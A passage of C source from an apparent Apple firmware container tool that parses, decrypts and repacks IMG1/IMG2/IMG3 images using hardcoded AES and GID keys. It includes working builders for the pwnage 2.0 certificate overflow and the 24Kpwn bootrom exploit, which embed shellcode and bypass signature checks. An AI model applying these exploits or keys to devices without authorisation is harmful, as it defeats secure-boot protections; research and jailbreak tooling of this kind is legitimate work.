/* Container operations shared by IMG1, IMG2 and IMG3. */
#include "container.h"
#include "common.h"
#include "payloads/24kpwn_s5l8720.h"
#include "payloads/24kpwn_s5l8720_srom.h"
#include "payloads/24kpwn_s5l8920.h"
#include "payloads/24kpwn_s5l8920_srom.h"
#include "codec.h"
#include "aes.h"
#include "asr.h"
#include "img4.h"
#include "sha.h"
#include <ctype.h>
#include <limits.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* S5L8900 key 0x837, shared by encrypted 8900/IMG2 firmware images. */
static const unsigned char s5l8900_key_837[16] = {
    0x18, 0x84, 0x58, 0xa6, 0xd1, 0x50, 0x34, 0xdf,
    0xe3, 0x86, 0xf2, 0x3b, 0x61, 0xd4, 0x37, 0x74};
static const unsigned char zero_iv[16] = {0};

static const Gid s5l8930_gid = {
    .key = {0xe7, 0x7f, 0x3e, 0x9c, 0x5e, 0x6c, 0x00, 0x08,
            0x6a, 0xa7, 0xb6, 0x8e, 0x58, 0x99, 0x4a, 0x63,
            0x9c, 0xc3, 0x60, 0xd6, 0x02, 0x7c, 0x90, 0xb5,
            0x3e, 0xb8, 0xb3, 0xb0, 0x15, 0xf7, 0x2f, 0x56},
    .size = 32};
static const Gid pseudo_gid = {
    .key = {0x5f, 0x65, 0x02, 0x95, 0xe1, 0xff, 0xfc, 0x97,
            0xce, 0x77, 0xab, 0xd4, 0x9d, 0xd9, 0x55, 0xb3},
    .size = 16, .pseudo = 1};

static int parse_image(const Blob *b, Image *m, int lenient) {
  memset(m, 0, sizeof(*m));
  const unsigned char *p = b->p;
  size_t n = b->n;
  if (n >= 4 && !memcmp(p, "8900", 4)) {
    if (n < 0x800 || memcmp(p + 4, "1.0", 3) || p[7] < 1 || p[7] > 4)
      return fail("invalid IMG1 header");
    size_t size = rd(p + 12), sig = rd(p + 16), cert = rd(p + 20),
           len = rd(p + 24);
    if (!size || sig < size || cert < sig || cert - sig < 0x80 ||
        cert > n - 0x800 || len > n - 0x800 - cert)
      return fail("invalid IMG1 bounds");
    m->format = 1;
    m->encryption = p[7];
    m->encrypted = p[7] == 1 || p[7] == 3;
    m->off = 0x800;
    m->size = size;
    m->header = 0x800;
    return 0;
  }
  if (n >= 4 && !memcmp(p, "2gmI", 4)) {
    if (n < 0x400)
      return fail("truncated IMG2 header");
    size_t pad = rd(p + 16), size = rd(p + 20);
    if (!size || pad < size || pad > n - 0x400)
      return fail("invalid IMG2 bounds");
    m->format = 2;
    m->off = 0x400;
    m->size = size;
    m->header = 0x400;
    return 0;
  }
  if (n >= 4 && !memcmp(p, "3gmI", 4)) {
    if (n < 20)
      return fail("invalid IMG3 header");
    size_t total = rd(p + 4), data = rd(p + 8);
    /* images read back from NOR carry alignment padding after the tags */
    if (lenient ? total < 20 || total > n || data > total - 20
                : total != n || data > n - 20 || rd(p + 12) > data)
      return fail("invalid IMG3 header");
    m->format = 3;
    m->encryption = 5;
    m->name = rd(p + 16);
    size_t pos = 20, data_count = 0, end = 20 + data;
    n = total;
    while (pos < end) {
      if (end - pos < 12 || m->count >= 128)
        return fail("invalid IMG3 tags");
      size_t len = rd(p + pos + 4), sz = rd(p + pos + 8);
      if (len < 12 || len > n - pos || sz > len - 12 || sz > end - pos - 12)
        return fail("invalid IMG3 tag bounds");
      m->fields[m->count][0] = pos;
      m->fields[m->count][1] = len;
      m->fields[m->count++][2] = sz;
      if (!memcmp(p + pos, "ATAD", 4) && !data_count++) {
        m->off = pos + 12;
        m->size = sz;
      }
      if (!memcmp(p + pos, "GABK", 4)) {
        if (sz < 8)
          return fail("truncated IMG3 kbag");
        uint32_t state = rd(p + pos + 12);
        if (state == 1 || state == 2)
          m->encrypted = 1;
      }
      pos += len;
    }
    if (data_count != 1 && !lenient)
      return fail("IMG3 requires one DATA tag");
    m->header = 20;
    return 0;
  }
  return fail("unsupported container magic");
}
static int parse(const Blob *b, Image *m) { return parse_image(b, m, 0); }

static void hexhash(const unsigned char *p, size_t n, char out[65]) {
  unsigned char d[32];
  sha256(p, n, d);
  for (int i = 0; i < 32; i++)
    sprintf(out + 2 * i, "%02x", d[i]);
  out[64] = 0;
}
static int inspect(const Blob *b, const Image *m) {
  const unsigned char *p = b->p;
  char digest[65];
  if (m->format == 1) {
    Blob x = {malloc(b->n - m->size), b->n - m->size};
    if (!x.p)
      return fail("out of memory");
    memcpy(x.p, p, m->off);
    memcpy(x.p + m->off, p + m->off + m->size, b->n - m->off - m->size);
    hexhash(x.p, x.n, digest);
    free(x.p);
  } else if (m->format == 2)
    hexhash(p, m->header, digest);
  else {
    size_t total = 0;
    for (size_t i = 0; i < m->count; i++) {
      size_t pos = m->fields[i][0];
      if (memcmp(p + pos, "ATAD", 4) && memcmp(p + pos, "GABK", 4))
        total += m->fields[i][1];
    }
    unsigned char *q = malloc(total ? total : 1);
    if (!q)
      return fail("out of memory");
    size_t at = 0;
    for (size_t i = 0; i < m->count; i++) {
      size_t pos = m->fields[i][0], len = m->fields[i][1];
      if (memcmp(p + pos, "ATAD", 4) && memcmp(p + pos, "GABK", 4)) {
        memcpy(q + at, p + pos, len);
        at += len;
      }
    }
    hexhash(q, total, digest);
    free(q);
  }
  const char *encryption = m->format == 1 && m->encryption == 1   ? "uid"
                           : m->format == 1 && m->encryption == 3 ? "key-0x837"
                           : m->format == 3 && m->encrypted       ? "kbag"
                                                                  : "none";
  printf("{\"format\":\"IMG%d\",\"encrypted\":%s,\"encryption\":\"%s\","
         "\"payload_offset\":%zu,\"payload_size\":%zu,\"header_size\":%zu,"
         "\"metadata_sha256\":\"%s\",\"name\":%u,\"type\":",
         m->format, m->encrypted ? "true" : "false", encryption, m->off,
         m->size, m->header, digest, m->name);
  if (m->format == 1)
    printf("null");
  else {
    size_t pos = m->format == 2 ? 4 : 16;
    printf("\"");
    for (int i = 3; i >= 0; i--)
      printf("\\u%04x", p[pos + i]);
    printf("\"");
  }
  printf(",\"fields\":[");
  for (size_t i = 0; i < m->count; i++) {
    size_t pos = m->fields[i][0];
    printf("%s{\"tag\":\"", i ? "," : "");
    for (size_t j = 0; j < 4; j++)
      printf("\\u%04x", p[pos + j]);
    printf("\",\"offset\":%zu,\"length\":%zu,\"size\":%zu}", pos,
           m->fields[i][1], m->fields[i][2]);
  }
  printf("],\"keybags\":[");
  int first = 1;
  Img3Kbag bag;
  for (size_t i = 0; i < m->count; i++) {
    int status = img3_kbag(b, m, i, &bag);
    if (status < 0)
      continue;
    if (status)
      return fail("invalid IMG3 kbag");
    printf("%s{\"state\":%u,\"bits\":%u,\"data\":\"",
           first ? "" : ",", bag.state, bag.bits);
    print_hex(bag.data, bag.plain_n);
    printf("\"}");
    first = 0;
  }
  puts("]}");
  return 0;
}
static int parse_aes_key(const char *hex, unsigned char key[32], size_t *size) {
  return unhex(hex, key, size, 32) ||
         (*size != 16 && *size != 24 && *size != 32);
}

static int parse_ivkey(const char *key, const char *iv, unsigned char ivkey[48],
                       size_t *key_size) {
  size_t iv_size;
  if (!key || !iv || unhex(iv, ivkey, &iv_size, 16) || iv_size != 16 ||
      parse_aes_key(key, ivkey + 16, key_size))
    return fail("encrypted payload requires a valid IV and AES key");
  return 0;
}

static int decrypt_bytes(unsigned char *p, size_t n, const unsigned char *key,
                         size_t key_size, const unsigned char iv[16]) {
  if (n % 16 || (key_size != 16 && key_size != 24 && key_size != 32))
    return fail("invalid AES-CBC input");
  aes_cbc_decrypt(key, (int)key_size * 8, iv, p, n);
  return 0;
}
static int decrypt_hex(unsigned char *p, size_t n, const char *keyhex,
                       const char *ivhex) {
  unsigned char ivkey[48];
  size_t key_size;
  return parse_ivkey(keyhex, ivhex, ivkey, &key_size) ||
         decrypt_bytes(p, n, ivkey + 16, key_size, ivkey);
}
static int encrypt_hex(unsigned char *p, size_t n, const char *keyhex,
                       const char *ivhex) {
  unsigned char key[32], iv[16];
  size_t key_size = 0, iv_size = 0;
  if (!keyhex || !ivhex || unhex(keyhex, key, &key_size, sizeof(key)) ||
      unhex(ivhex, iv, &iv_size, sizeof(iv)) || iv_size != 16 ||
      (key_size != 16 && key_size != 24 && key_size != 32) || n % 16)
    return fail("encryption requires a valid IV and AES key and block input");
  aes_cbc_encrypt(key, (int)key_size * 8, iv, p, n);
  return 0;
}

int img3_kbag(const Blob *file, const Image *image, size_t i, Img3Kbag *out) {
  const unsigned char *tag = file->p + image->fields[i][0];
  size_t n = image->fields[i][2];
  if (memcmp(tag, "GABK", 4))
    return -1;
  if (n < 8)
    return 1;
  out->state = rd(tag + 12);
  out->bits = rd(tag + 16);
  out->data = tag + 20;
  out->avail = n - 8;
  out->plain_n = 16 + out->bits / 8;
  out->wrapped_n = (out->plain_n + 15) & ~(size_t)15;
  return (out->bits != 128 && out->bits != 192 && out->bits != 256) ||
         out->avail < out->plain_n;
}

static int unwrap_kbag(const Blob *b, const Image *m, Img3Options *options) {
  const Gid *gid = &options->gid;
  if (m->format != 3 || !m->encrypted)
    return fail("GID decryption requires an encrypted IMG3");
  Img3Kbag bag;
  for (size_t i = 0; i < m->count; i++) {
    if (img3_kbag(b, m, i, &bag) || bag.state != (gid->dev ? 2u : 1u) ||
        (gid->pseudo && bag.bits != 128) || bag.wrapped_n > bag.avail)
      continue;
    memcpy(options->ivkey, bag.data, bag.wrapped_n);
    if (decrypt_bytes(options->ivkey, bag.wrapped_n, gid->key, gid->size,
                      zero_iv))
      return 1;
    options->key_size = bag.bits / 8;
    return 0;
  }
  const char *kind = gid->dev ? "development" : "production";
  return gid->pseudo ? failf("pseudo-GID requires a %s AES-128 kbag", kind)
                     : failf("GID requires a valid %s kbag", kind);
}

int img3_unwrap_key(const Blob *file, const Image *image,
                    Img3Options *options) {
  return unwrap_kbag(file, image, options);
}

static int decompress_kernel(const unsigned char *p, size_t n, Blob *out) {
  if (codec_detect(p, n) != CODEC_LZSS)
    return fail("invalid compressed kernel");
  return codec_decode(p, n, 0, out, NULL);
}

static int compress_kernel(const unsigned char *p, size_t n, Blob *out) {
  Buf packed = {0};
  if (codec_encode(CODEC_LZSS, p, n, NULL, NULL, &packed)) {
    buf_free(&packed);
    return fail("kernel compression failed");
  }
  out->p = packed.p;
  out->n = packed.n;
  return 0;
}

static int decode(const Blob *b, const Image *m, Img3Options *options,
                  int decompress, Blob *out) {
  if (options->gid.size && unwrap_kbag(b, m, options))
    return 1;
  unsigned char *p = malloc(m->size ? m->size : 1);
  if (!p)
    return fail("out of memory");
  memcpy(p, b->p + m->off, m->size);
  size_t n = m->size;
  if (m->encrypted) {
    size_t cipher_n = n;
    if (m->format == 3 && n % 16) {
      size_t available = 0;
      for (size_t i = 0; i < m->count; i++)
        if (m->fields[i][0] + 12 == m->off)
          available = m->fields[i][1] - 12;
      size_t padded = (n + 15) & ~(size_t)15;
      if (padded <= available) {
        size_t j = n;
        while (j < padded && b->p[m->off + j] == 0)
          j++;
        cipher_n = j != padded ? padded : n & ~(size_t)15;
      } else
        cipher_n = n & ~(size_t)15;
      if (cipher_n > n) {
        unsigned char *larger = realloc(p, cipher_n);
        if (!larger) {
          free(p);
          return fail("out of memory");
        }
        p = larger;
        memcpy(p + n, b->p + m->off + n, cipher_n - n);
      }
    }
    int failure;
    if (options->key_size)
      failure = decrypt_bytes(p, cipher_n, options->ivkey + 16,
                              options->key_size, options->ivkey);
    else if (m->format == 1 && m->encryption == 3)
      failure = decrypt_bytes(p, cipher_n, s5l8900_key_837,
                              sizeof(s5l8900_key_837), zero_iv);
    else
      failure = fail("encrypted payload requires a valid IV and AES key");
    if (!cipher_n || failure) {
      free(p);
      return 1;
    }
  }
  if (n >= 4 && !memcmp(p, "2gmI", 4)) {
    Blob nested = {p, n};
    Image inner;
    if (parse(&nested, &inner) || inner.format != 2) {
      free(p);
      return fail("invalid nested IMG2");
    }
    memmove(p, p + inner.off, inner.size);
    n = inner.size;
  }
  if (decompress && n >= 8 && !memcmp(p, "complzss", 8)) {
    Blob raw = {0};
    if (decompress_kernel(p, n, &raw)) {
      free(p);
      return 1;
    }
    free(p);
    p = raw.p;
    n = raw.n;
  }
  out->p = p;
  out->n = n;
  return 0;
}
static int extract(const Blob *b, const Image *m, const char *out,
                   Img3Options *options, int decompress) {
  Blob payload = {0};
  if (decode(b, m, options, decompress, &payload))
    return 1;
  int result = write_blob(out, payload.p, payload.n);
  free(payload.p);
  return result;
}
static int replace_img2(const Blob *b, const unsigned char *payload, size_t n,
                        Blob *out) {
  if (n > UINT32_MAX)
    return fail("IMG2 payload too large");
  out->n = 0x400 + n;
  out->p = malloc(out->n);
  if (!out->p)
    return fail("out of memory");
  memcpy(out->p, b->p, 0x400);
  memcpy(out->p + 0x400, payload, n);
  wr(out->p + 16, (uint32_t)n);
  wr(out->p + 20, (uint32_t)n);
  wr(out->p + 0x64, crc32_iso(out->p, 0x64));
  return 0;
}
static int replace_img1(const Blob *b, const unsigned char *payload, size_t n,
                        Blob *out) {
  const unsigned char *p = b->p;
  size_t sig = rd(p + 16), cert = rd(p + 20), len = rd(p + 24);
  if (n > UINT32_MAX - 0x80 || cert != sig + 0x80 || 0x800 + cert + len != b->n)
    return fail("IMG1 footer offsets are inconsistent");
  size_t footer = b->n - (0x800 + sig);
  out->n = 0x800 + n + footer;
  out->p = malloc(out->n);
  if (!out->p)
    return fail("out of memory");
  memcpy(out->p, p, 0x800);
  out->p[7] = p[7] <= 2 ? 2 : 4;
  wr(out->p + 12, (uint32_t)n);
  wr(out->p + 16, (uint32_t)n);
  wr(out->p + 20, (uint32_t)n + 0x80);
  unsigned char digest[20];
  sha1(out->p, 0x40, digest);
  aes_ecb_encrypt(s5l8900_key_837, 128, digest);
  memcpy(out->p + 0x40, digest, 16);
  memcpy(out->p + 0x800, payload, n);
  memcpy(out->p + 0x800 + n, p + 0x800 + sig, footer);
  return 0;
}
static int replace_img3(const Blob *b, const Image *m,
                        const unsigned char *payload, size_t n, Blob *out) {
  if (n > UINT32_MAX - 32)
    return fail("IMG3 payload too large");
  size_t total = 20, pad = (4 - n % 4) % 4, signature = 0;
  for (size_t i = 0; i < m->count; i++) {
    size_t pos = m->fields[i][0];
    if (!memcmp(b->p + pos, "GABK", 4))
      continue;
    total += !memcmp(b->p + pos, "ATAD", 4) ? 12 + n + pad : m->fields[i][1];
  }
  if (total > UINT32_MAX)
    return fail("IMG3 too large");
  out->p = calloc(1, total);
  if (!out->p)
    return fail("out of memory");
  out->n = total;
  memcpy(out->p, b->p, 20);
  wr(out->p + 4, (uint32_t)total);
  wr(out->p + 8, (uint32_t)(total - 20));
  size_t at = 20;
  for (size_t i = 0; i < m->count; i++) {
    size_t pos = m->fields[i][0], len = m->fields[i][1];
    if (!memcmp(b->p + pos, "GABK", 4))
      continue;
    if (!memcmp(b->p + pos, "HSHS", 4))
      signature = at - 20;
    if (!memcmp(b->p + pos, "ATAD", 4)) {
      memcpy(out->p + at, "ATAD", 4);
      wr(out->p + at + 4, (uint32_t)(12 + n + pad));
      wr(out->p + at + 8, (uint32_t)n);
      memcpy(out->p + at + 12, payload, n);
      at += 12 + n + pad;
    } else {
      memcpy(out->p + at, b->p + pos, len);
      at += len;
    }
  }
  wr(out->p + 12, (uint32_t)signature);
  return 0;
}
static int replace(const Blob *b, const Image *m, const Blob *raw,
                   const char *path, const char *key, const char *iv) {
  Blob out = {0}, inner = {0}, packed = {0}, decoded = {0};
  const unsigned char *payload = raw->p;
  size_t payload_size = raw->n;
  int result = 0;

  if (m->format != 3) {
    const unsigned char *original = b->p + m->off;
    size_t original_size = m->size;
    if (m->format == 1 && m->encrypted) {
      decoded.n = original_size;
      decoded.p = malloc(decoded.n);
      if (!decoded.p) {
        result = fail("out of memory");
        goto done;
      }
      memcpy(decoded.p, original, decoded.n);
      int failure = !key && !iv && m->encryption == 3
                        ? decrypt_bytes(decoded.p, decoded.n, s5l8900_key_837,
                                        sizeof(s5l8900_key_837), zero_iv)
                        : decrypt_hex(decoded.p, decoded.n, key, iv);
      if (failure) {
        result = 1;
        goto done;
      }
      original = decoded.p;
    }
    if (original_size >= 4 && !memcmp(original, "2gmI", 4) &&
        !(payload_size >= 4 && !memcmp(payload, "2gmI", 4))) {
      Blob source = {(unsigned char *)original, original_size};
      Image nested;
      if (parse(&source, &nested) || nested.format != 2 ||
          replace_img2(&source, payload, payload_size, &inner)) {
        result = 1;
        goto done;
      }
      payload = inner.p;
      payload_size = inner.n;
    } else if (original_size >= 8 && !memcmp(original, "complzss", 8) &&
               !(payload_size >= 8 && !memcmp(payload, "complzss", 8))) {
      if (compress_kernel(raw->p, raw->n, &packed)) {
        result = 1;
        goto done;
      }
      if (m->format == 1 && original_size >= 0x180) {
        size_t extent = 0x180 + ((size_t)original[16] << 24) +
                        ((size_t)original[17] << 16) +
                        ((size_t)original[18] << 8) + original[19];
        if (extent > original_size || packed.n < 0x180) {
          result = fail("IMG1 kernel compression envelope is truncated");
          goto done;
        }
        size_t tail = original_size - extent;
        unsigned char *preserved = malloc(packed.n + tail);
        if (!preserved) {
          result = fail("out of memory");
          goto done;
        }
        memcpy(preserved, packed.p, packed.n);
        memcpy(preserved + 20, original + 20, 0x180 - 20);
        memcpy(preserved + packed.n, original + extent, tail);
        free(packed.p);
        packed.p = preserved;
        packed.n += tail;
      }
      payload = packed.p;
      payload_size = packed.n;
    }
  }
  result = m->format == 1   ? replace_img1(b, payload, payload_size, &out)
           : m->format == 2 ? replace_img2(b, payload, payload_size, &out)
                            : replace_img3(b, m, payload, payload_size, &out);
  if (!result)
    result = write_blob(path, out.p, out.n);
done:
  free(decoded.p);
  free(inner.p);
  free(packed.p);
  free(out.p);
  return result;
}
int container_inspect(const char *source) {
  Blob input = {0};
  Image image;
  if (read_blob(source, &input))
    return 1;
  int result = parse(&input, &image);
  if (!result)
    result = inspect(&input, &image);
  free(input.p);
  return result;
}

int container_extract(const char *source, const char *output,
                             Img3Options *options, int decompress) {
  Blob input = {0};
  Image image;
  if (read_blob(source, &input))
    return 1;
  int result = parse(&input, &image);
  if (!result)
    result = extract(&input, &image, output, options, decompress);
  free(input.p);
  return result;
}

int container_replace(const char *source, const char *payload,
                             const char *output, const char *key,
                             const char *iv) {
  Blob input = {0}, raw = {0};
  Image image;
  if (read_blob(source, &input))
    return 1;
  int result = parse(&input, &image);
  if (!result && !read_blob(payload, &raw))
    result = replace(&input, &image, &raw, output, key, iv);
  else if (!result)
    result = 1;
  free(raw.p);
  free(input.p);
  return result;
}

/* The default redirect, 0x200057ec, forces verify-success; a resident
   installer passes its own entry. */

static void pwnage_tail(unsigned char t[0x54], uint32_t redirect) {
  memset(t, 0, 0x54);
  t[0x30] = 1;
  wr(t + 0x50, redirect);
}

/* Stock S5L8900 IMG1 certificates are 0xc0a bytes; a pwnage 2.0 one is 0xc5e. */
static int pwnage_classify(const Blob *b, const Image *m, size_t *cert_start,
                           int *patched) {
  const unsigned char *p = b->p;
  if (m->format != 1 || m->encrypted)
    return fail("pwnage 2.0 requires a plaintext IMG1 image");
  size_t size = rd(p + 12), sig = rd(p + 16), cert = rd(p + 20),
         len = rd(p + 24);
  if (size != m->size || sig != size || cert != size + 0x80)
    return fail("unexpected S5L8900 IMG1 certificate layout");
  size_t start = 0x800 + cert;
  if (start + len != b->n)
    return fail("unexpected S5L8900 IMG1 certificate layout");
  if (len == 0xc0a && p[start + 0x8be] == 0x4b && p[start + 0xb08] == 0x01) {
    *cert_start = start;
    *patched = 0;
    return 0;
  }
  unsigned char tail[0x54];
  pwnage_tail(tail, PWNAGE_DEFAULT_REDIRECT);
  if (len == 0xc5e && p[start + 0x8be] == 0x9f && p[start + 0xb08] == 0x55 &&
      !memcmp(p + b->n - 0x54, tail, 0x54)) {
    *cert_start = start;
    *patched = 1;
    return 0;
  }
  return fail("unexpected S5L8900 IMG1 certificate layout");
}

/* Overflow the IMG1 certificate: 0x54-byte tail and two flipped length bytes. */
int container_pwnage(const char *source, const char *output,
                            uint32_t redirect) {
  Blob input = {0}, tmpl = {0}, out = {0};
  Image image;
  size_t start = 0;
  int patched = 0;
  if (read_blob(source, &input))
    return 1;
  int result = parse(&input, &image);
  if (!result && image.format == 1 && image.encrypted && image.encryption == 3) {
    Blob clear = {0};
    unsigned char *p = malloc(image.size ? image.size : 1);
    if (!p)
      result = fail("out of memory");
    else {
      memcpy(p, input.p + image.off, image.size);
      result = decrypt_bytes(p, image.size, s5l8900_key_837,
                             sizeof(s5l8900_key_837), zero_iv) ||
               replace_img1(&input, p, image.size, &clear);
      free(p);
    }
    if (!result) {
      free(input.p);
      input = clear;
      result = parse(&input, &image);
    } else
      free(clear.p);
  }
  if (!result)
    result = pwnage_classify(&input, &image, &start, &patched);
  if (!result && patched)
    result = write_blob(output, input.p, input.n);
  if (result || patched) {
    free(input.p);
    return result;
  }
  unsigned char tail[0x54];
  pwnage_tail(tail, redirect);
  tmpl.n = input.n + 0x54;
  tmpl.p = malloc(tmpl.n);
  if (!tmpl.p) {
    free(input.p);
    return fail("out of memory");
  }
  memcpy(tmpl.p, input.p, input.n);
  memcpy(tmpl.p + input.n, tail, 0x54);
  tmpl.p[start + 0x8be] = 0x9f;
  tmpl.p[start + 0xb08] = 0x55;
  wr(tmpl.p + 24, 0xc0a + 0x54);
  result = replace_img1(&tmpl, tmpl.p + 0x800, image.size, &out);
  if (!result && (out.n < 0x54 || memcmp(out.p + out.n - 0x54, tail, 0x54)))
    result = fail("pwnage 2.0 overflow tail changed");
  if (!result)
    result = write_blob(output, out.p, out.n);
  free(out.p);
  free(tmpl.p);
  free(input.p);
  return result;
}

/* Per-bootrom 24Kpwn parameters; srom is the embedded SecureROM slice. */
typedef struct {
  const char *board;
  unsigned int base;
  unsigned int stack_address;
  const unsigned char *srom;
  unsigned int srom_len;
  const unsigned char *shellcode;
  unsigned int shellcode_len;
} K24Device;

static const K24Device k24_devices[] = {
    {"n88", 0x84000000, 0x84033ea4,
     SROM_24KPWN_S5L8920, sizeof(SROM_24KPWN_S5L8920),
     PAYLOAD_24KPWN_S5L8920, sizeof(PAYLOAD_24KPWN_S5L8920)},
    {"n72", 0x22000000, 0x2202fe24,
     SROM_24KPWN_S5L8720, sizeof(SROM_24KPWN_S5L8720),
     PAYLOAD_24KPWN_S5L8720, sizeof(PAYLOAD_24KPWN_S5L8720)},
};

static const K24Device *k24_lookup(const char *board) {
  for (unsigned int i = 0; i < sizeof(k24_devices) / sizeof(*k24_devices); i++)
    if (!strcmp(board, k24_devices[i].board))
      return &k24_devices[i];
  return NULL;
}

/* 24Kpwn (0x24000 segment overflow). Port of ipwndfu image3_24Kpwn.exploit(). */
int container_24kpwn(const char *templatePath, const char *payloadPath,
                            const char *output, const char *key, const char *iv,
                            const char *board) {
  const K24Device *dev = k24_lookup(board);
  if (!dev)
    return fail("unknown --24kpwn board (use n88 or n72)");
  unsigned int shellcode_len = dev->shellcode_len;
  Blob tb = {0}, raw = {0}, out = {0};
  Image m;
  if (read_blob(templatePath, &tb))
    return 1;
  int result = parse(&tb, &m);
  if (!result && (m.format != 3 || m.name != 0x696c6c62))
    result = fail("--24kpwn requires an IMG3 LLB template");
  if (!result && read_blob(payloadPath, &raw))
    result = 1;
  if (!result && raw.n != m.size)
    result = fail("--24kpwn payload size must equal the LLB DATA size");
  if (!result)
    result = encrypt_hex(raw.p, raw.n, key, iv);
  if (result)
    goto done;

  /* SHSH only marks the end of the signed region; its signature is unused. */
  size_t signed_size = rd(tb.p + 12);
  if (20 + signed_size + 4 > tb.n ||
      memcmp(tb.p + 20 + signed_size, "HSHS", 4)) {
    result = fail("LLB template has no SHSH tag after its signed region");
    goto done;
  }
  size_t overhead = (4 + 12 + 64 + 12 + 12) + shellcode_len;
  if (0x24000 < overhead + 20 + signed_size + 12) {
    result = fail("LLB signed region is too large for 24Kpwn");
    goto done;
  }
  size_t padding = 0x24000 - overhead - (20 + signed_size + 12);
  uint32_t shellcode_address =
      dev->base + 1 + (uint32_t)(20 + signed_size + 12 + padding);

  size_t data_off = m.off;
  if (data_off < 20 || data_off + m.size > 20 + signed_size) {
    result = fail("LLB DATA tag is not inside the signed region");
    goto done;
  }

  out.n = 0x24200;
  out.p = calloc(1, out.n);
  if (!out.p) {
    result = fail("out of memory");
    goto done;
  }
  memcpy(out.p, "3gmI", 4);
  wr(out.p + 4, 0x24200);
  wr(out.p + 8, 0x241bc);
  wr(out.p + 12, 0x23f88);
  memcpy(out.p + 16, "blli", 4);
  size_t at = 20;
  memcpy(out.p + at, tb.p + 20, signed_size);
  memcpy(out.p + at + (data_off - 20), raw.p, m.size);
  at += signed_size;
  memcpy(out.p + at, "PK42", 4);
  wr(out.p + at + 4, (uint32_t)(12 + padding + shellcode_len + 4));
  wr(out.p + at + 8, (uint32_t)(padding + shellcode_len + 4));
  memcpy(out.p + at + 12 + padding, dev->shellcode, shellcode_len);
  wr(out.p + at + 12 + padding + shellcode_len, shellcode_address);
  at += 12 + padding + shellcode_len + 4;
  /* Empty SHSH and CERT; 24Kpwn disables the check, so no signature. */
  memcpy(out.p + at, "HSHS", 4);
  wr(out.p + at + 4, 12 + 64);
  wr(out.p + at + 8, 64);
  at += 12 + 64;
  memcpy(out.p + at, "TREC", 4);
  wr(out.p + at + 4, 12);
  wr(out.p + at + 8, 0);
  at += 12;
  /* Overflow tag: SecureROM slice and the overwritten stack slot. */
  memcpy(out.p + at, "PK42", 4);
  wr(out.p + at + 4, 12 + 512);
  wr(out.p + at + 8, 512);
  memcpy(out.p + at + 12, dev->srom, dev->srom_len);
  wr(out.p + at + 12 + dev->srom_len, dev->stack_address);
  at += 12 + 512;
  if (at != out.n) {
    result = fail("24Kpwn layout did not reach 0x24200");
    goto done;
  }
  result = write_blob(output, out.p, out.n);
done:
  free(out.p);
  free(raw.p);
  free(tb.p);
  return result;
}

static int kernel_extent(const Blob *data, size_t *extent) {
  if (data->n < 0x180 || memcmp(data->p, "complzss", 8))
    return fail("invalid kernel compression template");
  size_t compressed = ((size_t)data->p[16] << 24) |
                      ((size_t)data->p[17] << 16) |
                      ((size_t)data->p[18] << 8) | data->p[19];
  *extent = 0x180 + compressed;
  return !compressed || *extent > data->n
             ? fail("invalid kernel compression length")
             : 0;
}

static int apply_kernel_template(const Blob *source, Blob *encoded,
                                 size_t *trailer_bytes) {
  size_t original_end, encoded_end;
  if (kernel_extent(source, &original_end) ||
      kernel_extent(encoded, &encoded_end))
    return 1;
  size_t original_tail = source->n - original_end;
  *trailer_bytes = original_tail;
  size_t encoded_tail = encoded->n - encoded_end;
  if ((!original_tail && encoded_tail) ||
      (encoded_tail &&
       (encoded_tail != original_tail ||
        memcmp(encoded->p + encoded_end, source->p + original_end,
               original_tail))))
    return fail("repacked kernel trailer differs from template");
  if (original_tail && !encoded_tail) {
    if (encoded->n > SIZE_MAX - original_tail)
      return fail("kernel output too large");
    unsigned char *expanded = realloc(encoded->p, encoded->n + original_tail);
    if (!expanded)
      return fail("out of memory");
    encoded->p = expanded;
    memcpy(encoded->p + encoded->n, source->p + original_end,
           original_tail);
    encoded->n += original_tail;
  }
  memcpy(encoded->p + 20, source->p + 20, 0x180 - 20);
  return 0;
}

int container_kernel(const char *source, const char *destination,
                            int compress, const char *template) {
  Blob input = {0}, output = {0}, stock = {0};
  size_t trailer_bytes = 0;
  if (read_blob(source, &input))
    return 1;
  int result = 0;
  if (compress) {
    result = compress_kernel(input.p, input.n, &output);
  } else {
    result = decompress_kernel(input.p, input.n, &output);
  }
  if (!result && template) {
    if (read_blob(template, &stock))
      result = 1;
    else
      result = apply_kernel_template(&stock, &output, &trailer_bytes);
  }
  if (!result)
    result = write_blob(destination, output.p, output.n);
  if (!result && template)
    printf("{\"stock_kernel_trailer_bytes\":%zu}\n", trailer_bytes);
  free(stock.p);
  free(output.p);
  free(input.p);
  return result;
}

static int is_container(const unsigned char *p, size_t n) {
  return n >= 4 && (!memcmp(p, "8900", 4) || !memcmp(p, "2gmI", 4) ||
                    !memcmp(p, "3gmI", 4));
}

static int rootfs_key_try(const Blob *rd, const AsrRootfs *fs,
                          const char *platform) {
  uint8_t pass[32], key[ASR_MAX_WRAPPED];
  size_t keylen;
  asr_passphrase(rd->p, rd->n, platform, pass);
  if (asr_unwrap(fs, pass, key, &keylen))
    return 0;
  for (size_t i = 0; i < keylen; i++)
    printf("%02x", key[i]);
  putchar('\n');
  return 1;
}

int container_rootfs_key(const char *source, const char *rootfs,
                                const char *platform, Img3Options *options) {
  Blob input = {0}, rd = {0};
  AsrRootfs fs;
  int found = 0;
  if (read_blob(source, &input))
    return 1;
  if (is_container(input.p, input.n)) {
    Image image;
    if (parse(&input, &image) || decode(&input, &image, options, 0, &rd))
      goto out;
  } else if (img4_magic(input.p, input.n)) {
    Img4 img;
    if (img4_parse(input.p, input.n, &img) || !img.has_im4p)
      goto out;
    if (img.im4p.keybag && !options->key_size) {
      fail("encrypted IM4P ramdisk requires -iv and -k");
      goto out;
    }
    rd.n = img.im4p.data_n;
    rd.p = malloc(rd.n ? rd.n : 1);
    if (!rd.p) {
      fail("out of memory");
      goto out;
    }
    memcpy(rd.p, img.im4p.data, rd.n);
    if (img.im4p.keybag)
      aes_cbc_decrypt(options->ivkey + 16, (int)options->key_size * 8,
                      options->ivkey, rd.p, rd.n & ~(size_t)15);
  } else {
    rd = input;
    input.p = NULL;
  }
  if (rd.n == 0 || rd.n > UINT32_MAX) {
    fail("ramdisk must be smaller than 4 GiB and not empty");
    goto out;
  }
  if (asr_rootfs_open(rootfs, &fs))
    goto out;
  if (platform) {
    char name[32];
    size_t len = strlen(platform);
    if (len >= sizeof(name)) {
      fail("platform name too long");
      goto out;
    }
    for (size_t i = 0; i <= len; i++)
      name[i] = (char)tolower((unsigned char)platform[i]);
    found = rootfs_key_try(&rd, &fs, name);
  } else {
